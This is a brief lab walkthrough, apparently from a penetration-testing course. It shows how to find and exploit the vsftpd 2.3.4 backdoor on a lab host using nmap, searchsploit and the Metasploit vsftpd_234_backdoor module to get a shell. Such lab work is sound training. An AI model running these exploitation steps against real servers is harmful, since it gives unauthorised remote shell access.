# Vulnerable FTP Server

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a vulnerable FTP server will be accessible at **demo.ine.local**.

**Objective:** Exploit the server using suitable Metasploit module and get a shell on the target.

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (76).png" alt=""><figcaption></figcaption></figure>

```sh
searchsploit vsftpd 2.3.4
```

<figure><img src="../../../../.gitbook/assets/image (77).png" alt=""><figcaption></figcaption></figure>

```
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set rhosts demo.ine.local
run
```

<figure><img src="../../../../.gitbook/assets/image (78).png" alt=""><figcaption></figcaption></figure>
